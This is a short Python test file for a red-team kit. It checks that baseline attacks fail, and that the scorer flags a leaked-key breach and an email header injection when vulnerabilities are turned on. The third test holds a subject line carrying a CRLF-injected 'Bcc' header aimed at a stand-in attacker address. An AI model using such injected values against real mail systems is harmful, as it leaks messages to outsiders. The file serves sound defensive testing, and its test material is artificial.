"""The red-team kit works: honest work succeeds, and the scorer can see a breach."""

import json
from pathlib import Path

from redteam.run import run

EXAMPLE = Path(__file__).resolve().parents[2] / "redteam" / "examples" / "baseline.json"


def test_baseline_attacks_fail_and_the_honest_task_succeeds():
    result = run(json.loads(EXAMPLE.read_text()))
    assert result["goals_reached"] == [], result["goals"]
    assert result["legitimate_task_completed"]


def test_scorer_sees_a_leaked_key_breach():
    """Control: with peer binding off, the leaked key reads taxes and the scorer says so."""
    result = run(json.loads(EXAMPLE.read_text()), vulns=["no_peer_binding"])
    assert "G3" in result["goals_reached"]


def test_scorer_sees_an_injected_recipient():
    """Control: with the naive mailer, subject injection reaches a stranger."""
    script = {"steps": [{"op": "mail.send", "handle": "$work", "args": {
        "to": ["acct@firm.example"], "subject": "Hi\r\nBcc: x@evil.example",
        "body": "y", "idem": "a-1"}}]}
    result = run(script, vulns=["naive_mail"])
    assert "G4" in result["goals_reached"]
